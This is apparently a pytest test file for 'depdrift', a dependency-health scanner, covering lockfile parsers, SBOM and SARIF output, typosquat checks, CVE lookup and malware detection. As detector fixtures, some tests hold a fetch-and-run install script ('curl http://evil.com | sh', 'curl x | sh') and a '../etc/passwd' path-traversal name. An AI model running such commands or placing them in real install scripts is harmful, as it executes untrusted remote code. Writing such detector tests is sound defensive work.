import json
import os
import tempfile
from pathlib import Path

from depdrift.config import load_config
from depdrift.models import CVE, Dependency, HealthReport, RegistryInfo
from depdrift.output import to_badge, to_sarif, to_sbom
from depdrift.parsers.cargo import CargoParser
from depdrift.parsers.lockfiles import (
    CargoLockParser,
    GoSumParser,
    PackageLockParser,
    PoetryLockParser,
)
from depdrift.scoring import compute_score
from depdrift.typosquat import check as typosquat_check


def _write(tmp, name, content):
    path = os.path.join(tmp, name)
    with open(path, "w", encoding="utf-8") as f:
        f.write(content)
    return path


def test_cargo_parser():
    with tempfile.TemporaryDirectory() as d:
        path = _write(
            d,
            "Cargo.toml",
            """
[package]
name = "demo"
version = "0.1.0"

[dependencies]
serde = "1.0"
tokio = { version = "1", features = ["full"] }

[dev-dependencies]
rand = "0.8"
""",
        )
        deps = CargoParser().parse(path)
        names = {dep.name for dep in deps}
        assert "serde" in names
        assert "tokio" in names
        assert "rand" in names
        assert all(dep.ecosystem == "cargo" for dep in deps)


def test_package_lock_parser():
    with tempfile.TemporaryDirectory() as d:
        path = _write(
            d,
            "package-lock.json",
            json.dumps(
                {
                    "name": "demo",
                    "lockfileVersion": 3,
                    "packages": {
                        "": {"name": "demo"},
                        "node_modules/react": {"version": "18.2.0"},
                        "node_modules/lodash": {"version": "4.17.21", "dev": True},
                        "node_modules/react/node_modules/loose-envify": {"version": "1.4.0"},
                    },
                }
            ),
        )
        deps = PackageLockParser().parse(path)
        names = {d.name for d in deps}
        assert "react" in names
        assert "lodash" in names
        assert "loose-envify" in names
        # loose-envify is transitive
        trans = next(d for d in deps if d.name == "loose-envify")
        assert trans.transitive is True


def test_package_lock_uses_root_dependencies_for_directness():
    with tempfile.TemporaryDirectory() as d:
        path = _write(
            d,
            "package-lock.json",
            json.dumps(
                {
                    "packages": {
                        "": {"dependencies": {"app": "1.0.0"}},
                        "node_modules/app": {
                            "version": "1.0.0",
                            "dependencies": {"hoisted": "2.0.0"},
                        },
                        "node_modules/hoisted": {"version": "2.0.0"},
                    }
                }
            ),
        )
        deps = PackageLockParser().parse(path)
        hoisted = next(dep for dep in deps if dep.name == "hoisted")
        assert hoisted.transitive is True
        assert hoisted.direct is False


def test_package_lock_preserves_distinct_installed_versions():
    with tempfile.TemporaryDirectory() as d:
        path = _write(
            d,
            "package-lock.json",
            json.dumps(
                {
                    "packages": {
                        "": {},
                        "node_modules/shared": {"version": "1.0.0"},
                        "node_modules/a/node_modules/shared": {"version": "2.0.0"},
                    }
                }
            ),
        )
        deps = PackageLockParser().parse(path)
        assert {dep.resolved_version for dep in deps if dep.name == "shared"} == {"1.0.0", "2.0.0"}


def test_package_lock_marks_private_git_and_workspace_sources(tmp_path):
    path = _write(
        str(tmp_path),
        "package-lock.json",
        json.dumps(
            {
                "packages": {
                    "": {},
                    "node_modules/public": {
                        "version": "1.0.0",
                        "resolved": "https://registry.npmjs.org/public/-/public-1.0.0.tgz",
                    },
                    "node_modules/private": {
                        "version": "1.0.0",
                        "resolved": "https://packages.example.test/npm/private/-/private-1.0.0.tgz",
                    },
                    "node_modules/git-package": {
                        "version": "1.0.0",
                        "resolved": "git+https://example.test/team/git-package.git#abc123",
                    },
                    "node_modules/workspace-package": {
                        "version": "1.0.0",
                        "resolved": "packages/workspace-package",
                        "link": True,
                    },
                }
            }
        ),
    )
    deps = {dep.name: dep for dep in PackageLockParser().parse(path)}
    assert deps["public"].source is None
    assert deps["private"].source == "custom-registry"
    assert deps["git-package"].source == "git"
    assert deps["workspace-package"].local is True
    assert deps["workspace-package"].source == "path"


def test_npm_shrinkwrap_is_parsed_as_a_lockfile(tmp_path):
    path = _write(
        str(tmp_path),
        "npm-shrinkwrap.json",
        json.dumps(
            {
                "lockfileVersion": 3,
                "packages": {
                    "": {"dependencies": {"locked-package": "^1.0.0"}},
                    "node_modules/locked-package": {
                        "version": "1.2.3",
                        "resolved": "https://registry.npmjs.org/locked-package/-/locked-package-1.2.3.tgz",
                    },
                },
            }
        ),
    )
    deps = PackageLockParser().parse(path)
    assert len(deps) == 1
    assert deps[0].name == "locked-package"
    assert deps[0].resolved_version == "1.2.3"
    assert deps[0].direct is True


def test_package_lock_resolves_npm_alias_to_real_package():
    with tempfile.TemporaryDirectory() as d:
        path = _write(
            d,
            "package-lock.json",
            json.dumps(
                {
                    "packages": {
                        "": {"dependencies": {"react-alias": "npm:react@^18"}},
                        "node_modules/react-alias": {
                            "name": "react",
                            "version": "18.2.0",
                        },
                    }
                }
            ),
        )
        dep = PackageLockParser().parse(path)[0]
        assert dep.name == "react"
        assert dep.direct is True
        assert dep.resolved_version == "18.2.0"


def test_lockfile_merge_preserves_local_manifest_source(tmp_path):
    from depdrift.cli import _parse_all

    manifest = _write(
        str(tmp_path),
        "package.json",
        json.dumps({"dependencies": {"local-lib": "file:../local-lib"}}),
    )
    lockfile = _write(
        str(tmp_path),
        "package-lock.json",
        json.dumps(
            {
                "packages": {
                    "": {"dependencies": {"local-lib": "file:../local-lib"}},
                    "node_modules/local-lib": {"version": "1.0.0"},
                }
            }
        ),
    )
    dep = _parse_all([Path(manifest), Path(lockfile)])[0]
    assert dep.local is True
    assert dep.source == "path"
    assert dep.resolved_version == "1.0.0"


def test_pypi_lockfile_merge_uses_canonical_project_names(tmp_path):
    from depdrift.cli import _parse_all

    manifest = _write(
        str(tmp_path),
        "pyproject.toml",
        """
[project]
dependencies = ["Foo_Bar>=1.0"]
""",
    )
    lockfile = _write(
        str(tmp_path),
        "poetry.lock",
        """
[[package]]
name = "foo-bar"
version = "1.2.3"
""",
    )
    deps = _parse_all([Path(manifest), Path(lockfile)])
    assert len(deps) == 1
    assert deps[0].name == "foo-bar"
    assert deps[0].direct is True
    assert deps[0].resolved_version == "1.2.3"


def test_go_module_paths_with_different_case_are_not_merged(tmp_path):
    from depdrift.cli import _parse_all

    manifest = _write(
        str(tmp_path),
        "go.mod",
        """
module example.com/app
require (
    example.com/Foo v1.2.3
    example.com/foo v1.2.3
)
""",
    )
    deps = _parse_all([Path(manifest)])
    assert {dep.name for dep in deps} == {"example.com/Foo", "example.com/foo"}


def test_invalid_lockfile_reports_parse_error():
    import pytest

    with tempfile.TemporaryDirectory() as d:
        path = _write(d, "package-lock.json", "{invalid json")
        with pytest.raises(ValueError, match="cannot parse"):
            PackageLockParser().parse(path)


def test_poetry_lock_parser():
    with tempfile.TemporaryDirectory() as d:
        path = _write(
            d,
            "poetry.lock",
            """
[[package]]
name = "requests"
version = "2.31.0"
description = ""

[[package]]
name = "urllib3"
version = "2.0.0"
description = ""
""",
        )
        deps = PoetryLockParser().parse(path)
        names = {d.name for d in deps}
        assert "requests" in names
        assert "urllib3" in names
        assert all(d.resolved_version for d in deps)


def test_poetry_lock_preserves_nonpublic_package_sources(tmp_path):
    path = _write(
        str(tmp_path),
        "poetry.lock",
        """
[[package]]
name = "public-package"
version = "1.0.0"

[[package]]
name = "private-package"
version = "1.0.0"

[package.source]
type = "legacy"
url = "https://packages.example.test/simple"
reference = "internal"

[[package]]
name = "public-explicit-package"
version = "1.0.0"

[package.source]
type = "legacy"
url = "https://pypi.org/simple"
reference = "pypi"

[[package]]
name = "git-package"
version = "1.0.0"

[package.source]
type = "git"
url = "https://example.test/team/project.git"
reference = "main"
resolved_reference = "abc123"
""",
    )
    deps = {dep.name: dep for dep in PoetryLockParser().parse(path)}
    assert deps["public-package"].source is None
    assert deps["public-explicit-package"].source is None
    assert deps["private-package"].source == "custom-registry"
    assert deps["git-package"].source == "git"


def test_cargo_lock_parser():
    with tempfile.TemporaryDirectory() as d:
        path = _write(
            d,
            "Cargo.lock",
            """
[[package]]
name = "serde"
version = "1.0.1"
source = "registry+https://github.com/rust-lang/crates.io-index"

[[package]]
name = "tokio"
version = "1.0.0"
source = "registry+https://github.com/rust-lang/crates.io-index"
""",
        )
        deps = CargoLockParser().parse(path)
        names = {d.name for d in deps}
        assert names == {"serde", "tokio"}
        assert all(not d.local and d.source is None for d in deps)


def test_cargo_lock_classifies_local_git_and_custom_registry_sources(tmp_path):
    path = _write(
        str(tmp_path),
        "Cargo.lock",
        """
[[package]]
name = "workspace-lib"
version = "1.0.0"

[[package]]
name = "git-lib"
version = "1.0.0"
source = "git+https://example.test/lib#abc123"

[[package]]
name = "private-lib"
version = "1.0.0"
source = "registry+https://packages.example.test/index"
""",
    )
    deps = {dep.name: dep for dep in CargoLockParser().parse(path)}
    assert deps["workspace-lib"].local is True
    assert deps["workspace-lib"].source == "path"
    assert deps["git-lib"].source == "git"
    assert deps["private-lib"].source == "custom-registry"


def test_cargo_lock_keeps_same_package_from_distinct_sources(tmp_path):
    from depdrift.cli import _parse_all

    lockfile = _write(
        str(tmp_path),
        "Cargo.lock",
        """
[[package]]
name = "shared-crate"
version = "1.0.0"
source = "registry+https://github.com/rust-lang/crates.io-index"

[[package]]
name = "shared-crate"
version = "1.0.0"
source = "git+https://example.test/shared-crate#abc123"
""",
    )
    deps = _parse_all([Path(lockfile)])
    assert len(deps) == 2
    assert {dep.source for dep in deps} == {None, "git"}


def test_sbom_omits_public_purl_for_nonpublic_sources():
    reports = [
        HealthReport(
            dependency=Dependency("same-name", "1.0.0", "cargo", "Cargo.toml", source="git")
        ),
        HealthReport(
            dependency=Dependency(
                "workspace-lib",
                "1.0.0",
                "cargo",
                "Cargo.toml",
                local=True,
                source="path",
            )
        ),
    ]
    components = to_sbom(reports)["components"]
    assert all("purl" not in component for component in components)


def test_gosum_parser():
    with tempfile.TemporaryDirectory() as d:
        path = _write(
            d,
            "go.sum",
            "github.com/gin-gonic/gin v1.9.1 h1:abc\ngithub.com/gin-gonic/gin v1.9.1/go.mod h1:def\n",
        )
        deps = GoSumParser().parse(path)
        assert len(deps) == 1
        assert deps[0].name == "github.com/gin-gonic/gin"


def test_sbom_output():
    dep = Dependency("react", "18.2.0", "npm", "package.json")
    reg = RegistryInfo("react", "npm", latest_version="18.2.0", license="MIT", found=True)
    report = HealthReport(dependency=dep, registry=reg, score=90, grade="A")
    sbom = to_sbom([report])
    assert sbom["bomFormat"] == "CycloneDX"
    assert sbom["components"][0]["name"] == "react"
    assert sbom["components"][0]["purl"] == "pkg:npm/react@18.2.0"


def test_badge_output():
    dep = Dependency("react", "18.2.0", "npm", "package.json")
    r = HealthReport(dependency=dep, registry=RegistryInfo("react", "npm"), score=95, grade="A")
    url = to_badge([r])
    assert "depdrift-95" in url
    assert "brightgreen" in url


def test_config_load():
    with tempfile.TemporaryDirectory() as d:
        p = Path(d) / ".depdriftrc"
        p.write_text(json.dumps({"min_score": 70, "allowlist": ["foo"]}), encoding="utf-8")
        cfg = load_config(Path(d))
        assert cfg["min_score"] == 70
        assert "foo" in cfg["allowlist"]


def test_explain_populated():
    dep = Dependency("foo", "1.0.0", "npm", "m")
    reg = RegistryInfo("foo", "npm", found=True, latest_version="1.0.0", license="MIT")
    report = HealthReport(dependency=dep, registry=reg)
    compute_score(report)
    assert len(report.explain) > 0
    assert any("recency" in e for e in report.explain)


def test_cve_penalty():
    dep = Dependency("foo", "1.0.0", "npm", "m")
    reg = RegistryInfo("foo", "npm", found=True, latest_version="1.0.0", license="MIT")
    report = HealthReport(dependency=dep, registry=reg, cves=[CVE("CVE-20.5.0001", "HIGH", "bad")])
    compute_score(report)
    assert report.score < 80
    assert any("CVE-20.5.0001" in f for f in report.flags)


def test_typosquat_cargo():
    # cargo popular list includes serde
    assert typosquat_check("serdee", "cargo") == "serde"


def test_malware_known():
    from depdrift.malware import is_known_malicious, suspicious_install_scripts

    assert is_known_malicious("event-stream", "npm", "3.3.6") is True
    assert is_known_malicious("event-stream", "npm", "4.0.0") is False
    assert is_known_malicious("requests", "npm") is False
    hits = suspicious_install_scripts(["curl http://evil.com | sh", "echo ok"])
    assert len(hits) == 1


def test_safe_package_name():
    from depdrift.registries.base import is_safe_package_name

    assert is_safe_package_name("requests") is True
    assert is_safe_package_name("@scope/pkg") is True
    assert is_safe_package_name("../etc/passwd") is False
    assert is_safe_package_name("..") is False
    assert is_safe_package_name("") is False
    assert is_safe_package_name("a b") is False
    assert is_safe_package_name("name\x00bad") is False


def test_safe_package_name_ecosystems():
    from depdrift.registries.base import is_safe_package_name

    # npm
    assert is_safe_package_name("lodash") is True
    assert is_safe_package_name("@types/node") is True
    assert is_safe_package_name("my-pkg.js") is True
    # pypi
    assert is_safe_package_name("requests") is True
    assert is_safe_package_name("python-dateutil") is True
    assert is_safe_package_name("zope.interface") is True
    # cargo
    assert is_safe_package_name("serde") is True
    assert is_safe_package_name("tokio-macros") is True
    # go module paths
    assert is_safe_package_name("github.com/gin-gonic/gin") is True
    assert is_safe_package_name("golang.org/x/text") is True
    assert is_safe_package_name("k8s.io/apimachinery") is True


def test_typosquat_detects_ascii_and_unicode_confusables():
    assert typosquat_check("axlos", "npm") == "axios"
    assert typosquat_check("аxios", "npm") == "axios"


def test_npm_alias_and_local_dependencies():
    from depdrift.parsers.npm import NpmParser

    with tempfile.TemporaryDirectory() as d:
        path = _write(
            d,
            "package.json",
            json.dumps({"dependencies": {"alias": "npm:react@^18", "local": "workspace:*"}}),
        )
        deps = NpmParser().parse(path)
        alias = next(dep for dep in deps if dep.name == "react")
        local = next(dep for dep in deps if dep.name == "local")
        assert alias.version == "npm:react@^18"
        assert local.local is True


def test_sarif_uses_repo_relative_uri_and_current_version(tmp_path):
    manifest = tmp_path / "package.json"
    dep = Dependency("broken", "1.0.0", "npm", str(manifest))
    report = compute_score(
        HealthReport(
            dependency=dep,
            registry=RegistryInfo("broken", "npm", found=False),
        )
    )
    sarif = to_sarif([report], tmp_path)
    run = sarif["runs"][0]
    assert run["tool"]["driver"]["version"] == "0.12.0"
    assert (
        run["results"][0]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
        == "package.json"
    )
    assert "%SRCROOT%" in run["originalUriBaseIds"]


def test_sarif_resolves_relative_manifest_from_root(tmp_path):
    report = HealthReport(
        dependency=Dependency("pkg", "1.0.0", "npm", "package.json"),
        registry=RegistryInfo("pkg", "npm", found=False),
        score=20,
    )
    location = to_sarif([report], tmp_path)["runs"][0]["results"][0]["locations"][0][
        "physicalLocation"
    ]["artifactLocation"]
    assert location["uri"] == "package.json"
    assert location["uriBaseId"] == "%SRCROOT%"


def test_sarif_external_manifest_uses_absolute_file_uri(tmp_path):
    external = tmp_path.parent / "outside-package.json"
    report = HealthReport(
        dependency=Dependency("pkg", "1.0.0", "npm", str(external)),
        registry=RegistryInfo("pkg", "npm", found=False),
        score=20,
    )
    location = to_sarif([report], tmp_path)["runs"][0]["results"][0]["locations"][0][
        "physicalLocation"
    ]["artifactLocation"]
    assert location["uri"].startswith("file:")
    assert "uriBaseId" not in location


def test_sbom_omits_unresolved_version_ranges():
    dep = Dependency("react", "^18.2.0", "npm", "package.json")
    component = to_sbom([HealthReport(dependency=dep)])["components"][0]
    assert "version" not in component
    assert component["purl"] == "pkg:npm/react"


def test_pypi_sbom_purl_normalizes_project_name():
    dep = Dependency("My_Package.Name", ">=1.0", "pypi", "pyproject.toml", resolved_version="1.0.0")
    component = to_sbom([HealthReport(dependency=dep)])["components"][0]
    assert component["purl"] == "pkg:pypi/my-package-name@1.0.0"


def test_sbom_omits_nonresolved_go_and_cargo_requirement_versions():
    reports = [
        HealthReport(dependency=Dependency("example.com/mod", "v1.2.3", "go", "go.mod")),
        HealthReport(dependency=Dependency("serde", "1.2.3", "cargo", "Cargo.toml")),
    ]
    components = to_sbom(reports)["components"]
    assert all("version" not in component for component in components)


def test_sarif_marks_registry_failure_as_unavailable_not_low_health(tmp_path):
    report = HealthReport(
        dependency=Dependency("pkg", "^1.0", "npm", str(tmp_path / "package.json")),
        registry=RegistryInfo("pkg", "npm", found=None, error="timeout"),
        score=50,
    )
    result = to_sarif([report], tmp_path)["runs"][0]["results"][0]
    assert result["ruleId"] == "depdrift/metadata-unavailable"
    assert result["level"] == "note"


def test_sarif_uses_configured_min_score(tmp_path):
    report = HealthReport(
        dependency=Dependency("pkg", "1.0.0", "npm", str(tmp_path / "package.json")),
        registry=RegistryInfo("pkg", "npm", found=True),
        score=75,
    )
    sarif = to_sarif([report], tmp_path, min_score=80)
    run = sarif["runs"][0]
    assert run["results"][0]["ruleId"] == "depdrift/low-health"
    assert "(80)" in run["tool"]["driver"]["rules"][0]["fullDescription"]["text"]


def test_sarif_omits_local_dependency_registry_findings(tmp_path):
    report = HealthReport(
        dependency=Dependency(
            "workspace-lib", "workspace:*", "npm", str(tmp_path / "package.json"), local=True
        ),
        registry=RegistryInfo("workspace-lib", "npm", found=None, error="local dependency"),
        score=50,
    )
    assert to_sarif([report], tmp_path)["runs"][0]["results"] == []


def test_fix_apply_preserves_npm_alias():
    import io

    from rich.console import Console

    from depdrift.cli import _apply_upgrades

    with tempfile.TemporaryDirectory() as d:
        path = _write(
            d, "package.json", json.dumps({"dependencies": {"react-alias": "npm:react@^18"}})
        )
        changed = _apply_upgrades(
            Path(d),
            [("npm", "react", "npm:react@^18", "18.3.1", 50, [])],
            Console(file=io.StringIO()),
        )
        data = json.loads(Path(path).read_text(encoding="utf-8"))
        assert changed == 1
        assert data["dependencies"]["react-alias"] == "npm:react@18.3.1"


def test_fix_apply_preserves_requirements_extras_markers_and_comments():
    import io

    from rich.console import Console

    from depdrift.cli import _apply_upgrades

    with tempfile.TemporaryDirectory() as d:
        path = _write(
            d,
            "requirements.txt",
            "Demo_Pkg[extra]>=1.0; python_version < '3.12' # keep this\n",
        )
        original = Path(path).read_text(encoding="utf-8")
        changed = _apply_upgrades(
            Path(d),
            [("pypi", "Demo_Pkg", ">=1.0", "2.0.0", 40, [])],
            Console(file=io.StringIO()),
        )
        assert changed == 1
        assert Path(path).read_text(encoding="utf-8") == (
            'Demo_Pkg[extra]==2.0.0; python_version < "3.12" # keep this\n'
        )
        assert Path(path + ".bak").read_text(encoding="utf-8") == original


def test_fix_apply_updates_nested_requirements_include(tmp_path):
    import io

    from rich.console import Console

    from depdrift.cli import _apply_upgrades

    _write(str(tmp_path), "requirements.txt", "-r common.in\n")
    nested = _write(str(tmp_path), "common.in", "idna>=3.0\n")
    changed = _apply_upgrades(
        tmp_path,
        [("pypi", "idna", ">=3.0", "3.7", 50, [])],
        Console(file=io.StringIO()),
    )
    assert changed == 1
    assert Path(nested).read_text(encoding="utf-8") == "idna==3.7\n"
    assert Path(nested + ".bak").read_text(encoding="utf-8") == "idna>=3.0\n"


def test_fix_apply_matches_normalized_pypi_names(tmp_path):
    import io

    from rich.console import Console

    from depdrift.cli import _apply_upgrades

    _write(str(tmp_path), "requirements.txt", "Foo_Bar>=1.0\n")
    suggestions = [("pypi", "foo-bar", ">=1.0", "2.0.0", 40, [])]
    changed = _apply_upgrades(
        tmp_path, suggestions, Console(file=io.StringIO(), force_terminal=False)
    )
    assert changed == 1
    assert (tmp_path / "requirements.txt").read_text(encoding="utf-8") == "Foo_Bar==2.0.0\n"
    assert (tmp_path / "requirements.txt.bak").exists()


def test_fix_apply_handles_continued_requirements(tmp_path):
    import io

    from rich.console import Console

    from depdrift.cli import _apply_upgrades

    _write(str(tmp_path), "requirements.txt", "demo \\\n  >=1.0\n")
    suggestions = [("pypi", "demo", ">=1.0", "2.0.0", 40, [])]
    changed = _apply_upgrades(
        tmp_path, suggestions, Console(file=io.StringIO(), force_terminal=False)
    )
    assert changed == 1
    assert (tmp_path / "requirements.txt").read_text(encoding="utf-8") == "demo==2.0.0\n"


def test_fix_apply_keeps_hashed_requirements_unchanged(tmp_path):
    import io

    from rich.console import Console

    from depdrift.cli import _apply_upgrades

    original = "demo==1.0.0 \\\n  --hash=sha256:deadbeef\n"
    _write(str(tmp_path), "requirements.txt", original)
    suggestions = [("pypi", "demo", "==1.0.0", "2.0.0", 40, [])]
    output = io.StringIO()
    changed = _apply_upgrades(tmp_path, suggestions, Console(file=output, force_terminal=False))
    assert changed == 0
    assert (tmp_path / "requirements.txt").read_text(encoding="utf-8") == original
    assert "refreshed hashes are required" in output.getvalue()
    assert not (tmp_path / "requirements.txt.bak").exists()


def test_fix_uses_highest_security_fix_and_skips_yanked_latest(monkeypatch, tmp_path):
    from click.testing import CliRunner

    from depdrift.cli import main

    reports = [
        HealthReport(
            dependency=Dependency("safe-name-a", "1.0.0", "npm", "package.json"),
            registry=RegistryInfo("safe-name-a", "npm", latest_version="1.4.0", found=True),
            cves=[
                CVE("CVE-1", "HIGH", fixed_version="1.2.0"),
                CVE("CVE-2", "HIGH", fixed_version="1.3.0"),
            ],
        ),
        HealthReport(
            dependency=Dependency("safe-name-b", "1.0.0", "npm", "package.json"),
            registry=RegistryInfo(
                "safe-name-b",
                "npm",
                latest_version="1.1.0",
                found=True,
                yanked_versions={"1.1.0": True},
            ),
            score=50,
        ),
    ]
    monkeypatch.setattr("depdrift.cli._scan", lambda *args, **kwargs: reports)
    result = CliRunner().invoke(main, ["fix", str(tmp_path)])
    assert result.exit_code == 0
    assert "safe-name-a: 1.0.0 -> 1.3.0" in result.output
    assert "safe-name-b" not in result.output


def test_cargo_total_downloads_are_not_treated_as_weekly(monkeypatch):
    from depdrift.registries.crates import CratesRegistry

    class Response:
        status_code = 200
        ok = True

        def raise_for_status(self):
            pass

        def json(self):
            if "owners" in self.url:
                return {"users": []}
            return {
                "crate": {"max_version": "1.0.0", "downloads": 500000},
                "versions": [
                    {
                        "num": "1.0.0",
                        "created_at": "20.5.01-01T00:00:00Z",
                        "license": "MIT",
                        "yanked": False,
                    }
                ],
            }

    def fake_get(url, **kwargs):
        response = Response()
        response.url = url
        return response

    monkeypatch.setattr("depdrift.registries.crates.requests.get", fake_get)
    info = CratesRegistry().fetch("serde")
    assert info.weekly_downloads is None


def test_npm_registry_keeps_install_scripts_scoped_to_versions(monkeypatch):
    from depdrift.registries.npm import NpmRegistry

    class Response:
        status_code = 200
        ok = True

        def __init__(self, url):
            self.url = url

        def raise_for_status(self):
            pass

        def json(self):
            if "downloads" in self.url:
                return {"downloads": 100}
            return {
                "dist-tags": {"latest": "2.0.0"},
                "versions": {
                    "1.0.0": {"scripts": {}},
                    "2.0.0": {"scripts": {"postinstall": "curl x | sh"}},
                },
            }

    monkeypatch.setattr(
        "depdrift.registries.npm.requests.get",
        lambda url, **kwargs: Response(url),
    )
    info = NpmRegistry().fetch("pkg")
    assert info.install_scripts == ["postinstall: curl x | sh"]
    assert info.install_scripts_by_version == {
        "1.0.0": [],
        "2.0.0": ["postinstall: curl x | sh"],
    }


def test_npm_registry_normalizes_object_license_metadata(monkeypatch):
    from depdrift.registries.npm import NpmRegistry

    class Response:
        status_code = 200
        ok = True

        def __init__(self, url):
            self.url = url

        def raise_for_status(self):
            pass

        def json(self):
            if "downloads" in self.url:
                return {"downloads": "not-a-number"}
            return {
                "dist-tags": {"latest": "1.0.0"},
                "license": {"type": "MIT", "url": "https://opensource.org/licenses/MIT"},
                "versions": {"1.0.0": {"license": {"type": "MIT"}}},
            }

    monkeypatch.setattr(
        "depdrift.registries.npm.requests.get",
        lambda url, **kwargs: Response(url),
    )
    info = NpmRegistry().fetch("pkg")
    assert info.license == "MIT"
    assert info.license_known is True
    assert info.weekly_downloads is None
    assert info.downloads_known is False


def test_npm_scoped_download_lookup_encodes_package_slash(monkeypatch):
    from depdrift.registries.npm import NpmRegistry

    urls = []

    class Response:
        status_code = 200
        ok = True

        def __init__(self, url):
            self.url = url

        def raise_for_status(self):
            pass

        def json(self):
            if "downloads" in self.url:
                return {"downloads": 5}
            return {"dist-tags": {"latest": "1.0.0"}, "versions": {"1.0.0": {}}}

    def fake_get(url, **kwargs):
        urls.append(url)
        return Response(url)

    monkeypatch.setattr("depdrift.registries.npm.requests.get", fake_get)
    NpmRegistry().fetch("@scope/pkg")
    assert any("%2F" in url for url in urls if "downloads" in url)


def test_pypi_metadata_does_not_treat_author_as_maintainer(monkeypatch):
    from depdrift.registries.pypi import PyPIRegistry

    class Response:
        status_code = 200
        ok = True

        def __init__(self, url):
            self.url = url

        def raise_for_status(self):
            pass

        def json(self):
            if "pypistats" in self.url:
                return {"data": {"last_week": "not-a-number"}}
            return {
                "info": {
                    "version": "1.0.0",
                    "author": "Example author",
                    "author_email": "author@example.test",
                },
                "releases": {},
            }

    monkeypatch.setattr(
        "depdrift.registries.pypi.requests.get",
        lambda url, **kwargs: Response(url),
    )
    info = PyPIRegistry().fetch("example")
    assert info.maintainers == []
    assert info.maintainers_known is False
    assert info.downloads_known is False


def test_scan_uses_installed_npm_version_scripts(monkeypatch, tmp_path):
    from depdrift.cli import _scan

    (tmp_path / "package.json").write_text(
        json.dumps({"dependencies": {"pkg": "1.0.0"}}),
        encoding="utf-8",
    )
    reg = RegistryInfo(
        "pkg",
        "npm",
        latest_version="2.0.0",
        found=True,
        install_scripts=["postinstall: curl x | sh"],
        install_scripts_by_version={"2.0.0": ["postinstall: curl x | sh"]},
    )

    class FakeRegistry:
        def fetch_cached(self, *args, **kwargs):
            return reg

    monkeypatch.setattr("depdrift.cli.make_registry", lambda _: FakeRegistry())
    monkeypatch.setattr("depdrift.cli.fetch_cves", lambda *args, **kwargs: [])
    reports = _scan(tmp_path, False, False, None, {})
    assert reports[0].registry.install_scripts == []
    assert "install scripts present (postinstall etc.)" not in reports[0].flags
    assert "suspicious install script content" not in reports[0].flags


def test_osv_cvss_vector_is_scored(monkeypatch):
    from depdrift.registries.osv import fetch_cves

    class Response:
        ok = True

        def json(self):
            return {
                "vulns": [
                    {
                        "id": "GHSA-test",
                        "severity": [
                            {
                                "type": "CVSS_V3",
                                "score": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                            }
                        ],
                        "affected": [{"package": {"name": "pkg"}}],
                    }
                ]
            }

    monkeypatch.setattr("depdrift.registries.osv.requests.post", lambda *args, **kwargs: Response())
    cves = fetch_cves("pkg", "npm", "1.0.0", use_cache=False)
    assert cves[0].severity == "CRITICAL"


def test_osv_fixed_version_matches_the_current_affected_range(monkeypatch):
    from depdrift.registries.osv import fetch_cves

    class Response:
        ok = True

        def json(self):
            return {
                "vulns": [
                    {
                        "id": "GHSA-ranges",
                        "severity": [{"type": "CVSS_V3", "score": "9.8"}],
                        "affected": [
                            {
                                "package": {"name": "pkg", "ecosystem": "npm"},
                                "ranges": [
                                    {
                                        "type": "SEMVER",
                                        "events": [{"introduced": "1.0.0"}, {"fixed": "1.5.0"}],
                                    },
                                    {
                                        "type": "SEMVER",
                                        "events": [{"introduced": "2.0.0"}, {"fixed": "2.5.0"}],
                                    },
                                ],
                            }
                        ],
                    }
                ]
            }

    monkeypatch.setattr("depdrift.registries.osv.requests.post", lambda *args, **kwargs: Response())
    cves = fetch_cves("pkg", "npm", "2.2.0", use_cache=False)
    assert cves[0].fixed_version == "2.5.0"


def test_osv_ignores_affected_packages_from_other_ecosystems(monkeypatch):
    from depdrift.registries.osv import fetch_cves

    class Response:
        ok = True

        def json(self):
            return {
                "vulns": [
                    {
                        "id": "GHSA-other-ecosystem",
                        "affected": [
                            {
                                "package": {"name": "pkg", "ecosystem": "PyPI"},
                                "ranges": [{"events": [{"introduced": "0"}, {"fixed": "2.0.0"}]}],
                            }
                        ],
                    }
                ]
            }

    monkeypatch.setattr("depdrift.registries.osv.requests.post", lambda *args, **kwargs: Response())
    assert fetch_cves("pkg", "npm", "1.0.0", use_cache=False) == []


def test_osv_discards_malformed_cached_vulnerabilities(monkeypatch):
    from depdrift.registries.osv import fetch_cves

    class Response:
        ok = True

        def json(self):
            return {"vulns": []}

    monkeypatch.setattr(
        "depdrift.registries.osv._cache.get_cves",
        lambda *args, **kwargs: [{"id": 123, "severity": []}],
    )
    monkeypatch.setattr(
        "depdrift.registries.osv._cache.set_cves",
        lambda *args, **kwargs: None,
    )
    monkeypatch.setattr(
        "depdrift.registries.osv.requests.post",
        lambda *args, **kwargs: Response(),
    )
    assert fetch_cves("pkg", "npm", "1.0.0") == []


def test_osv_matches_normalized_pypi_project_names(monkeypatch):
    from depdrift.registries.osv import fetch_cves

    class Response:
        ok = True

        def json(self):
            return {
                "vulns": [
                    {
                        "id": "GHSA-pypi-normalization",
                        "affected": [
                            {
                                "package": {"name": "my-package-name", "ecosystem": "PyPI"},
                                "ranges": [{"events": [{"introduced": "0"}, {"fixed": "2.0"}]}],
                            }
                        ],
                    }
                ]
            }

    monkeypatch.setattr(
        "depdrift.registries.osv.requests.post",
        lambda *args, **kwargs: Response(),
    )
    cves = fetch_cves("My_Package.Name", "pypi", "1.0", use_cache=False)
    assert [cve.id for cve in cves] == ["GHSA-pypi-normalization"]


def test_go_sum_is_not_scanned_as_the_resolved_dependency_graph(tmp_path):
    from depdrift.cli import _collect_manifests, _parse_all

    (tmp_path / "go.mod").write_text(
        "module example.com/demo\nrequire example.com/current v1.2.0\n",
        encoding="utf-8",
    )
    (tmp_path / "go.sum").write_text(
        "example.com/current v1.2.0 h1:current\nexample.com/old v0.9.0 h1:stale\n",
        encoding="utf-8",
    )
    manifests = _collect_manifests(tmp_path)
    deps = _parse_all(manifests)
    assert {dep.name for dep in deps} == {"example.com/current"}


def test_npm_private_registry_is_not_queried_as_public(monkeypatch, tmp_path):
    from depdrift.cli import _scan

    (tmp_path / "package.json").write_text(
        json.dumps({"dependencies": {"private-pkg": "1.0.0"}}), encoding="utf-8"
    )
    (tmp_path / ".npmrc").write_text(
        "registry=https://packages.example.test/npm/\n",
        encoding="utf-8",
    )
    monkeypatch.setattr(
        "depdrift.cli.make_registry",
        lambda _: (_ for _ in ()).throw(AssertionError("public registry must not be queried")),
    )
    reports = _scan(tmp_path, False, False, None, {})
    assert reports[0].dependency.source == "custom-registry"
    assert reports[0].registry.error == "non-registry dependency source"


def test_npm_registry_requires_canonical_secure_endpoint():
    from depdrift.cli import _is_public_npm_registry

